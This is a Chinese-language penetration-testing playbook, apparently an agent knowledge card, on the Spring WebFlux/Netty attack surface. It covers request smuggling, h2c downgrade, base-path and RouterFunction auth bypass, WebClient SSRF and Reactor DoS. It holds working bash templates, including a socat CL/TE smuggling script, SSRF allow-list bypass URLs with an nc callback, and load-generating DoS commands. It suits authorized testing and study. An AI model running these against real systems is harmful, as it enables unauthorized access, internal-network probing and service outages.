---
title: Spring Boot WebFlux / Netty 攻击面
categories: ["web"]
topics: ["Netty 请求走私与 HTTP/2 降级", "base-path 错配", "RouterFunction 鉴权绕过", "WebClient SSRF"]
signals: ["webflux", "reactor-netty", "RouterFunction", "spring.webflux.base-path", "h2c"]
load_when: 目标是响应式栈（WebFlux + Netty，无线程池日志、无 Tomcat 指纹），需要判断走私、base-path 错配、函数式端点绕过或 WebClient SSRF 时载入
---

# Spring Boot WebFlux / Netty 攻击面

> **适用版本**：Spring Boot 2.4–3.5 的 WebFlux 栈（Spring Framework 5.3/6.x、Reactor Netty 1.x、Netty 4.1）；Boot 3 起 Netty 为默认容器
> **最后更新**：2026-12-06
> **覆盖**：Netty 的 HEAD/CL/TE 解析差异与 h2c 走私、`spring.webflux.base-path` 误配、RouterFunction 鉴权盲区、WebClient 拼接 URL 的 SSRF、Reactor 阻塞与内存放大 DoS、WebFlux 下 Security matcher 差异
> **参考**：RFC 9112、Netty `HttpObjectDecoder` 文档、Spring WebFlux 参考、Spring Security Reactive 章节

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage
第一信号：响应头没有 `Server: Apache-Coyote`，错误页是 Reactor Netty 的默认 `{"error": ...}` 或纯文本；日志里线程名是 `reactor-http-nio-*` 而不是 `http-nio-8080-exec-*` —— 这是 WebFlux + Netty，不是 Spring MVC。

第二信号：应用自称「所有路径都在 `/api` 下」，但 `/api/api/x`、`/x`、`//api/x` 三种写法返回不一致；或者 Security 配置写 `pathMatchers("/admin/**")` 而实际入口是 `/api/admin/**` —— 典型的 `base-path` 与 matcher 视图分叉。

5 分钟 bash 清单（`T` 换目标，涉及路径一律 `--path-as-is`）：

```bash
# 1. 栈指纹：Netty 不返回 Server 头，靠错误体与 h2 支持判断
curl -s -D- http://T/ -o /dev/null | head -12
curl -s http://T/__no_such__ | head -c 300; echo
curl -s -o /dev/null -w 'h2c=%{http_code}\n' --http2-prior-knowledge http://T/ 2>/dev/null
# 2. base-path 差分
for p in '/admin/x' '/api/admin/x' '/api/api/admin/x' '//admin/x' '/api//admin/x'; do
  printf '%-24s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' --path-as-is "http://T$p")"
done
# 3. 函数式端点探测（RouterFunction 常用 /api 前缀 + 全方法匹配）
curl -s -o /dev/null -w 'GET=%{http_code} ' http://T/api/users
curl -s -o /dev/null -w 'PUT=%{http_code} ' -X PUT http://T/api/users -H 'Content-Type: application/json' -d '{}'
curl -s -o /dev/null -w 'TRACE=%{http_code}\n' -X TRACE http://T/api/users
# 4. 走私前置条件：前端是谁、是否保留 TE/CL 双头
curl -s -D- http://T/ -o /dev/null -H 'Transfer-Encoding: chunked' -H 'Content-Length: 4' --data-binary 'x'
# 5. 内存/流式端点（看是否支持 stream+json、大 body）
for ct in 'application/stream+json' 'text/event-stream' 'application/json'; do
  printf '%-24s %s\n' "$ct" "$(curl -s -o /dev/null -w '%{http_code}' -H "Accept: $ct" http://T/api/items)"
done
```

| 现象 | 推断 |
| --- | --- |
| 无 `Server` 头 / 线程名 `reactor-http-nio-*` | Reactor Netty 栈，路径不归一化 |
| `/x` 与 `/api/x` 都 200 且内容相同 | `base-path` 只作用在 handler 映射，Security 视图与之一致性待验 |
| `/api/api/x` 也 200 | base-path 被重复拼接，映射层剥离一次后仍命中 |
| 403 与 404 随「斜杠/分号」变化 | PathPattern 与 Netty 原始 URI 视图错位 |
| POST 带 `Transfer-Encoding: chunked` 返回 400 但 CL 生效 | Netty 默认更严格，走私要从前端代理差异入手 |
| `--http2-prior-knowledge` 成功 | 明文 h2 直连，存在降级面 |
| 大 body 返回 500 `DataBufferLimitException` | `spring.codec.max-in-memory-size` 默认 256KB，可作低成本 DoS 探针 |

## 核心知识点

### 1. Netty 的 HTTP/1.1 解析差异与走私
- Reactor Netty 的请求解析落在 `io.netty.handler.codec.http.HttpObjectDecoder`：默认 `validateHeaders=true`、`maxInitialLineLength=4096`、`maxHeaderSize=8192`、`maxChunkSize=8192`。头部校验严格意味着**大量经典 h1 走私变体在 Netty 侧直接 400**，但这恰恰制造了新的差异点：前端宽松、后端严格，攻击面从「后端误解析」变成「前后端对同一字节流的分帧不一致」。
- 三种可测的差异：
  - `Content-Length` + `Transfer-Encoding` 同时出现：Netty 的行为随版本变化（早期按 TE 优先，后续对冲突直接拒绝；重复且不一致的 CL 在较新 4.1.x 会报错）。前端若按 CL、后端按 TE（或反之）即形成 CL.TE / TE.CL。**必须实测目标版本**，不能照抄结论。
  - `Transfer-Encoding: chunked` 的变体：大小写、前导空格、`chunked, chunked`、`xchunked`、`Transfer-Encoding : chunked`（冒号前空格）。Netty 的 `validateHeaders` 会拒绝多数畸形头，但若前面挂的是 nginx/HAProxy，分帧在这一层就已确定。
  - 分块体的终止：`0\r\n\r\n` 之后若前端把剩余字节当下一请求、后端当 body，就是标准走私。观测手段是「一个连接发两个请求，看第二个响应是否属于第二个请求」。
- 判据不是读源码：构造一个连接打两次请求，用响应体差异（不同 endpoint 返回不同内容）判断谁在解析 body。

### 2. HTTP/2 降级与 h2c 升级
- `--http2-prior-knowledge` 打通说明明文 h2 直连可用。风险链是「外部 h1 → 代理 → 后端 h2c」或「外部 h2 → 代理降级 h1 → 后端」：
  - **h2c upgrade**：`Upgrade: h2c` + `HTTP2-Settings: <base64url(SETTINGS)>`。Netty 用 `CleartextHttp2ServerUpgradeHandler`/`HttpServerUpgradeHandler` 处理；若前端代理盲目转发 `Upgrade` 与 `Connection`，升级后的帧流可能被当作 h1 body，把后续请求藏进 body 里。
  - **h2 → h1 降级注入**：h2 的 `:path` 允许包含 `%0d%0a`（h2 不做行分帧），代理降级拼进 h1 请求行时若不转义，就是请求行注入 → 走私/缓存投毒。`%20`、`%3f` 在 `:path` 中的语义也与 h1 不同。
  - **伪头与真头冲突**：`Host` 与 `:authority` 不一致；`Content-Length` 与 h2 的 DATA 帧长度不一致。WebFlux 侧用 `ForwardedHeaderTransformer` 或 `UriComponentsBuilder.fromHttpRequest()` 时可能取到攻击者控制的 host → 绝对 URL 生成、重定向、SSRF 二次跳。
- 检测流程：先确认前后端各自支持的协议（`curl --http2` vs `--http2-prior-knowledge`），再在代理层做 CL/TE 组合，最后用 DNSLog/回连确认第二请求是否有独立效果。

### 3. `spring.webflux.base-path` 误配
- `spring.webflux.base-path=/api` 的作用点是 **handler 映射层**（注解 controller 与函数式端点都会被加上前缀），**不作用于 WebFilter / Security 过滤链**。所以安全规则看到的是完整原始路径。
- 两类错配后果：
  - 配置者以为 base-path 会被剥掉，于是写 `pathMatchers("/admin/**")`；实际请求是 `/api/admin/**`，规则不命中 → 落到 `anyRequest().permitAll()` 就是**未授权访问**（高概率，需实测确认版本行为）。
  - 反向：规则写成 `/api/admin/**` 而部署时 base-path 被反代剥掉（`X-Forwarded-Prefix`），规则永不命中 → 目标端点裸露。
- 更隐蔽的是**重复前缀仍能命中**：`/api/api/admin/x` 在部分版本里映射层剥一次后剩下 `/api/admin/x`，若存在一个 `/api/**` 的兜底 handler（函数式端点常见），就绕过了只为 `/api/admin/**` 写的规则。
- 验证要点：同一受保护路径分别用「无前缀 / 单前缀 / 双前缀 / 空段」四种写法打，记录 200/401/403/404 四种结果的分布。分布中出现「本该 401 却 200」即为错配。

### 4. RouterFunction 的鉴权盲区
- 函数式端点用 `RouterFunctions.route().GET("/api/users", handler)` 或 `nest(RequestPredicates.path("/api"), ...)` 注册，**不经过 `@RequestMapping` 注解**，很多扫描器与「按注解生成安全规则」的工具完全看不到它们。
- 常见盲区：
  - 规则按注解/包路径生成（如只对 `@RestController` 加 `@PreAuthorize`），RouterFunction 的 `HandlerFunction` 是 lambda，既无注解也无类名 → 无鉴权。
  - `RequestPredicates.all()` 兜底 route 放在最后，匹配任意方法（含 PUT/DELETE/TRACE），而安全规则只写了 `HttpMethod.GET`。
  - `route(...).before(...)` 里做鉴权时只检查了 path，没有检查 method 与 `Content-Type`；`nest()` 的前缀与实际 path 不一致（`nest(path("/api"), ...)` 内部又写了 `"/api/x"` → 实际是 `/api/api/x`）。
  - `RouterFunction` 的 `@Order` 与其它 `RouterFunction` bean 冲突，先注册的先赢，可能抢在受保护的映射之前。
- 枚举方法：不要靠猜。用 `GET/POST/PUT/DELETE/PATCH/HEAD/OPTIONS/TRACE` 对候选路径矩阵打一遍，关注 `Allow` 头与 405/404 的差异 —— 405 说明路由存在但方法不对，是 RouterFunction 存在的强信号。

### 5. WebClient 的 SSRF
- 四种引入方式，风险从高到低：
  - `WebClient.create(userInput)` / `WebClient.builder().baseUrl(userInput)`：攻击者直接控制 host，等于开放代理。
  - `webClient.get().uri(userInput)`：`uri(String)` 会把字符串当 **URI 模板**，绝对 URL（`http://169.254.169.254/...`）会覆盖 baseUrl；同时 `{}` 占位符处理会带来路径拼接/编码歧义。
  - `uri(uriBuilder -> uriBuilder.path(userInput))`：路径注入，`..%2f` 可能穿越到其它内部路径。
  - `bodyValue(userObj)` 里带 `@class`/多态字段：若目标也是 Spring，可能触发二次反序列化（低概率，需实测）。
- 绕过白名单的常见写法：`http://allowed.com@127.0.0.1/`、`http://127.0.0.1:80#@allowed.com`、十进制/八进制 IP（`http://2130706433/`）、IPv6 映射（`http://[::ffff:127.0.0.1]/`）、DNS rebinding（先解析到白名单 IP 再改）、大小写与尾点（`localhost.`、`LOCALHOST`）、以及 30x 跳转（`followRedirect(true)` 时白名单只校验首跳）。
- 关键默认值：Reactor Netty 的 `HttpClient` **默认不跟随重定向**，`WebClient` 也不。所以「跳转绕过」要求应用显式开了 `followRedirect`。反之若开了，就必须校验最终 URL 而不是首跳。
- 观测：把目标换成本机起的 listener（`nc -lvnp 9001`）或 DNSLog，看是否收到请求；再看响应体是否被回显到前端（盲 SSRF vs 有回显）。

### 6. Reactor 阻塞与内存放大 DoS
- **阻塞事件循环**：在 `reactor-http-nio-*` 线程上执行 `block()`、JDBC、`Thread.sleep`、同步 HTTP 会直接抛 `IllegalStateException: block()/blockFirst()/blockLast() are blocking, which is not supported in thread reactor-http-nio-N`，或者更糟——把 event loop 钉住，一条连接就拖慢全部请求。可测点：找一个「慢下游」接口，并发 50 观察整体 RTT 是否线性劣化。
- **无界并发**：`flatMap(f)` 默认并发 256，`flatMap(f, Integer.MAX_VALUE)`、`merge`、`concatMap` 误用会瞬间放出全部下游请求（对内部服务的放大攻击）。攻击者只需一个请求触发一个大集合。
- **内存放大**：`spring.codec.max-in-memory-size` 默认 256KB，超过抛 `DataBufferLimitException`；但 `DataBufferUtils.join`、`buffer()`、`collectList()` 在自定义 handler 里可绕过该限制把整个 body 读进堆。`onBackpressureBuffer()` 无参版本是无界的 → OOM。`DirectByteBuffer` 泄漏（未 `release()`）表现为直接内存耗尽而非堆 OOM，堆 dump 看不出来。
- **流式端点放大器**：`Accept: application/stream+json` / `text/event-stream` 时服务端持续产出，攻击者只读不消费 → 服务端缓冲区堆积。`Flux.interval` 类心跳端点尤其明显。
- 判定「已验证」的唯一方式是本地复现：起同版本应用，用一个请求打 `DataBufferLimitException`，再测并发下的 RTT 曲线。

### 7. WebFlux 下 Spring Security 的 matcher 差异
- WebFlux 只有 `PathPattern`，没有 `AntPathMatcher` 回退；`pathMatchers()` 是 `requestMatchers()` 的别名，`ServerWebExchangeMatchers.pathMatchers()` 同理。
- matcher 吃的是**exchange 上的原始路径**：Netty 不做 `//` 合并、不剥 `;`、不解 `%2F` 之外的规范化（`PathContainer` 按 `/` 切段后再逐段解码），所以 `//admin`、`/admin;/`、`/admin%2f..%2fpublic` 在 WebMVC 与 WebFlux 下结论可能相反。
- 链式规则细节：`securityMatcher()` 决定整条 `SecurityWebFilterChain` 是否生效；`csrf()` 默认开启（`CookieServerCsrfTokenRepository`），但函数式端点常被 `disable()`；`@EnableWebFluxSecurity` 与 `@EnableWebSecurity` 不可混用。
- 认证上下文传播：WebFlux 的 `SecurityContext` 在 `ReactorContext` 里，`@PreAuthorize` 依赖 `ReactiveSecurityContextHolder`；在 `flatMap` 里切了 `publishOn`/`subscribeOn` 又没把 context 写回时，方法级鉴权会看到空上下文 → **看似有注解，实际匿名放行**。
- 与 WebSocket/SSE 的组合：握手是一次 HTTP GET，能被 `pathMatchers` 覆盖；但握手后的帧处理不走过滤器链，鉴权必须在 `WebSocketHandler` 内自行校验（详见 GraphQL 订阅一节）。

## 攻击链与解题流程

### Step 1 确认栈与协议能力
**目的**：先分清 WebMVC/Tomcat 与 WebFlux/Netty，避免用错一整本 playbook。
**命令**：
```bash
curl -s -D- http://T/ -o /dev/null | sed -n '1,12p'
curl -s http://T/__nope__ | head -c 200; echo
curl -s -o /dev/null -w 'h2prior=%{http_code} ' --http2-prior-knowledge http://T/
curl -s -o /dev/null -w 'h2upgrade=%{http_code}\n' --http2 http://T/
curl -s -o /dev/null -w 'trace=%{http_code}\n' -X TRACE http://T/
```
**前提**：能发任意方法与自定义头。
**失败分支**：全部 403（前置 WAF）→ 先换 UA/路径编码把 WAF 绕开；h2 直接连接失败 → 走私走 h1 的 CL/TE 分支。

### Step 2 base-path 与前缀矩阵
**目的**：定位「Security 视图」与「映射视图」分叉点。
**命令**：
```bash
for p in '/admin/x' '/api/admin/x' '/api/api/admin/x' '//api/admin/x' '/api//admin/x' '/api/admin/x/' '/api/./admin/x'; do
  printf '%-26s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' --path-as-is "http://T$p")"
done
# 对照一条已知公开路径，确认不是全站 401
curl -s -o /dev/null -w 'pub=%{http_code}\n' http://T/login
```
**前提**：知道至少一个受保护路径与一个公开路径。
**失败分支**：全部 404 → base-path 猜错，用 `/actuator`、`/favicon.ico`、`/error` 反推真实前缀；全部 401 → 规则过宽，改测方法维度（Step 3）。

### Step 3 函数式端点枚举
**目的**：找出无注解、可能无鉴权的 `HandlerFunction`。
**命令**：
```bash
paths=(/api/users /api/items /api/orders /api/health /users /items /api/v1/users /api/users/1)
for p in "${paths[@]}"; do
  for m in GET POST PUT DELETE PATCH HEAD OPTIONS; do
    printf '%-6s %-18s %s\n' "$m" "$p" "$(curl -s -o /dev/null -w '%{http_code}' -X "$m" "http://T$p" -H 'Content-Type: application/json' -d '{}')"
  done
done | awk '$3!=404'
```
**前提**：响应码能区分 404/405/401/403/200。
**失败分支**：全是 404 → RouterFunction 前缀未知，用 ffuf 跑 `/api/FUZZ` 与 `/FUZZ` 双字典；出现大量 405 → 路由存在但方法受限，重点看 405 的 `Allow` 头。

### Step 4 SSRF 验证
**目的**：确认用户输入能控制出站请求的目标。
**命令**：
```bash
# 监听端
nc -lvnp 9001
# 触发端：四种常见注入点
curl -s 'http://T/api/fetch?url=http://127.0.0.1:9001/probe'
curl -s -X POST http://T/api/proxy -H 'Content-Type: application/json' -d '{"url":"http://127.0.0.1:9001/probe"}'
curl -s 'http://T/api/import?src=http://2130706433:9001/probe'      # 十进制 IP
curl -s 'http://T/api/import?src=http://allowed.example@127.0.0.1:9001/probe'
```
**前提**：目标进程能访问你的回连地址（同网段/VPN）。
**失败分支**：无回连 → 可能只允许 HTTPS 或走了白名单；改用 DNSLog（`xxx.dnslog.example`）确认是否有解析行为；再试 30x 跳转与 `file:`/`gopher:` scheme（Reactor Netty 仅支持 http/https，`file:` 需应用自行处理）。

### Step 5 DoS 与放大验证
**目的**：给出可量化证据（RTT 曲线、内存增长、异常日志），而不是「感觉能打」。
**命令**：
```bash
# 1) 单请求触发内存上限
curl -s -o /dev/null -w 'bigbody=%{http_code}\n' -X POST http://T/api/echo \
  -H 'Content-Type: application/json' --data-binary @<(head -c 2000000 /dev/zero | tr '\0' 'a')
# 2) 阻塞事件循环：50 并发打慢接口，看整体 RTT 是否劣化
seq 50 | xargs -P50 -I{} curl -s -o /dev/null -w '%{time_total}\n' http://T/api/slow
# 3) 消耗型订阅：只建连不读
curl -sN -H 'Accept: text/event-stream' http://T/api/stream --max-time 5 -o /dev/null
```
**前提**：有授权测试窗口；生产环境不要跑第 2 项的全量版本。
**失败分支**：200 且无耗时变化 → 该端点有背压或快速失败；`DataBufferLimitException` 说明限制生效（记录为「已验证的防护」而非漏洞）。

## 常见变体与绕过
- **CL.TE / TE.CL**：只在前后端解析器不同时成立。测法：同一 TCP 连接发两个请求，第二个用不同 endpoint，看响应归属。
- **TE 变体**：`chunked` 大小写混写、`Transfer-Encoding:\tchunked`、`Transfer-Encoding: chunked, identity`、以及 `Content-Length` 重复不同值（Netty 新版会拒，前端未必）。
- **h2c 升级走私**：`Upgrade: h2c` + 精心构造的 `HTTP2-Settings`；代理若转发 `Connection: Upgrade` 而自己不解析 h2 帧，剩余字节成了 h1 前缀。
- **`:path` 注入**：`%0d%0a`、`%20HTTP/1.1%0d%0a`，依赖代理是否做 h2→h1 转换且不转义。
- **host 混淆**：`Host` 与 `:authority` 冲突、`X-Forwarded-Host` 覆盖，影响绝对 URL 生成与 `redirect:` 目标。
- **路径归一化差异**：`//admin`、`/admin;/`、`/admin%2f..%2fpublic`、`/api/./admin`、`/%2e%2e/admin` —— WebFlux 侧不合并空段、不剥分号，WebMVC 侧会。
- **base-path 重复**：`/api/api/...` 命中兜底路由；配合 `nest()` 前缀重复更常见。
- **方法降级**：`HEAD`/`OPTIONS` 绕过按 `GET` 写的规则；`TRACE` 若开放可直接回显请求头。
- **CSRF 缺省关闭**：函数式端点常见 `csrf().disable()`，配合 Cookie 认证即可跨站打写操作。
- **流式放大器**：`stream+json` / SSE 只读不消费；`onBackpressureBuffer()` 无界。
- **WebClient 重定向白名单绕过**：白名单只校验首跳 URL 时，`302 Location: http://127.0.0.1/` 直达内网。

## 工具与脚本模板

### 依赖与版本
| 工具 | 版本建议 | 用途 |
| --- | --- | --- |
| curl | ≥7.86 | `--path-as-is`、`--http2-prior-knowledge`、`--http2` |
| Burp Suite + HTTP Request Smuggler | 最新 | CL/TE、h2 降级的手工与自动变体 |
| h2c/nghttp | nghttp2 ≥1.5x | 手工发 h2 帧、构造 `:path` 非法字符 |
| ffuf | ≥2.1 | RouterFunction 前缀枚举 |
| nc / socat | 任意 | SSRF 回连监听 |
| dnslog 平台 | 自建或公共服务 | 盲 SSRF 与走私确认 |
| hey / wrk | 最新 | 并发与 RTT 曲线 |
| reactor-tools | 最新 | 阻塞检测（`BlockHound`）用于本地复现 |
| ysoserial / JSON 探测 | 按需 | 仅当 WebClient 目标也是 Spring 时考虑二次反序列化 |

### 模板 1：方法 × 路径矩阵（只打非 404）
```bash
#!/usr/bin/env bash
# usage: ./routermatrix.sh http://T /api
set -u
base="$1"; prefix="$2"
words=(users user items orders health info admin login config env files upload download)
for w in "${words[@]}"; do
  for p in "$prefix/$w" "$prefix/$w/1" "/$w" "$prefix/v1/$w"; do
    for m in GET POST PUT DELETE PATCH HEAD OPTIONS TRACE; do
      read -r code size < <(curl -s -o /dev/null -w '%{http_code} %{size_download}' \
        -X "$m" "$base$p" -H 'Content-Type: application/json' --data-binary '{}' --max-time 6)
      [ "$code" = "404" ] && continue
      printf '%-7s %-24s %s %sB\n' "$m" "$p" "$code" "$size"
    done
  done
done
```

### 模板 2：走私分帧判定（单连接双请求）
```bash
#!/usr/bin/env bash
# usage: ./smuggle.sh host port   —— 需要本地装 socat；对比两次响应归属
set -u
host="${1:-T}"; port="${2:-80}"
{
  printf 'POST /api/echo HTTP/1.1\r\nHost: %s\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n' "$host"
  printf 'GET /api/health HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n' "$host"
} | timeout 8 socat - TCP:"$host":"$port" | tee /tmp/smuggle.out | head -60
echo '--- 若第一个响应体里出现 /api/health 的内容，则后端把第二请求当 body 解析（或反之） ---'
grep -c 'HTTP/1.1' /tmp/smuggle.out
```

## 易错点与验证
| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 WebFlux 当 WebMVC 测路径 | `//admin` 结论与文档相反 | 先读线程名/错误体确认栈，再选路径变体 |
| 认为 `spring.webflux.base-path` 会被 Security 剥掉 | `/admin/**` 规则对 `/api/admin/**` 不生效 | 前缀矩阵里出现「该 401 却 200」即为错配 |
| 405 当成「不存在」 | 漏掉 RouterFunction 的写操作入口 | 单独取 `Allow` 头，405 + Allow 说明路由存在 |
| `flatMap` 并发当成固定 256 安全 | 有端点写 `Integer.MAX_VALUE` | 单请求触发大集合，看下游 QPS 突增 |
| `DataBufferLimitException` 当漏洞 | 实际是防护生效 | 记录为已验证的防护，改测自定义 handler 是否绕过 |
| 走私只测一版 payload | 结论随 Netty 小版本翻转 | 至少测 CL.TE / TE.CL / TE 变体三组 |
| SSRF 没回连就判定不可用 | 只允许 https 或需认证 | 换 DNSLog、试 30x、试带凭据的 URL |
| 在 h1 上构造 `:path` 注入 | 伪头只在 h2 有意义 | 用 `curl --http2-prior-knowledge` 或 nghttp 发 |
| 忽略 `csrf().disable()` | 函数式端点写操作可跨站 | 带上 Cookie 从第三方 Origin 发 POST 看是否成功 |

## 进阶方向
- 写一个「Netty 版本指纹」侧信道：用畸形头（`Transfer-Encoding : chunked`、超长 initial line、重复 CL）触发的错误页差异推断 Netty 小版本，再对应该版本的分帧行为表。
- 系统化 h2→h1 降级矩阵：`%0d%0a`、`%00`、超长 `:path`、`Cookie` 拆分（h2 的 cookie 分片与 h1 合并），对每类代理（nginx/HAProxy/Envoy）建表。
- 把 base-path 错配做成静态审计项：grep 配置里的 `spring.webflux.base-path` 与 Security 配置里的 `pathMatchers` 前缀，直接比对字符串。
- Reactor 侧信道：利用 `DataBufferLimitException`、`IllegalStateException: block()`、`TimeoutException` 三类异常的响应差异判断内部实现，做无回显利用的探针。
- WebClient SSRF 的 DNS rebinding 实战：自建权威 DNS，TTL=0，第一跳白名单 IP、第二跳内网，验证 `followRedirect(false)` 下是否仍有二次解析。
- 与 WebSocket 组合：握手 GET 过 Security，帧内消息不带认证上下文；把这条规律扩展到 GraphQL 订阅与 STOMP。

## 参考来源
1. RFC 9112 — HTTP/1.1 Message Body Length（CL/TE 语义） — https://www.rfc-editor.org/rfc/rfc9112（访问于 2026-12-06）
2. Netty 4.1 — HttpObjectDecoder API — https://netty.io/4.1/api/io/netty/handler/codec/http/HttpObjectDecoder.html（访问于 2026-12-06）
3. Spring Framework — WebFlux Functional Endpoints — https://docs.spring.io/spring-framework/reference/web/webflux-functional.html（访问于 2026-12-06）
4. Spring Security — Reactive Authorization — https://docs.spring.io/spring-security/reference/reactive/authorization/authorize-http-requests.html（访问于 2026-12-06）
5. Spring Boot — Application Properties（`spring.webflux.base-path`、`spring.codec.max-in-memory-size`） — https://docs.spring.io/spring-boot/appendix/application-properties/index.html（访问于 2026-12-06）
6. Reactor Netty Reference — https://projectreactor.io/docs/netty/release/reference/index.html（访问于 2026-12-06）
7. Spring Framework — WebClient（URI 模板与 baseUrl 语义） — https://docs.spring.io/spring-framework/reference/web/webflux-webclient.html（访问于 2026-12-06）
8. PortSwigger — Request Smuggling — https://portswigger.net/web-security/request-smuggling（访问于 2026-12-06）
9. Spring Security CVE-2023-34034（WebFlux `**` 规则） — https://spring.io/security/cve-2023-34034（访问于 2026-12-06）
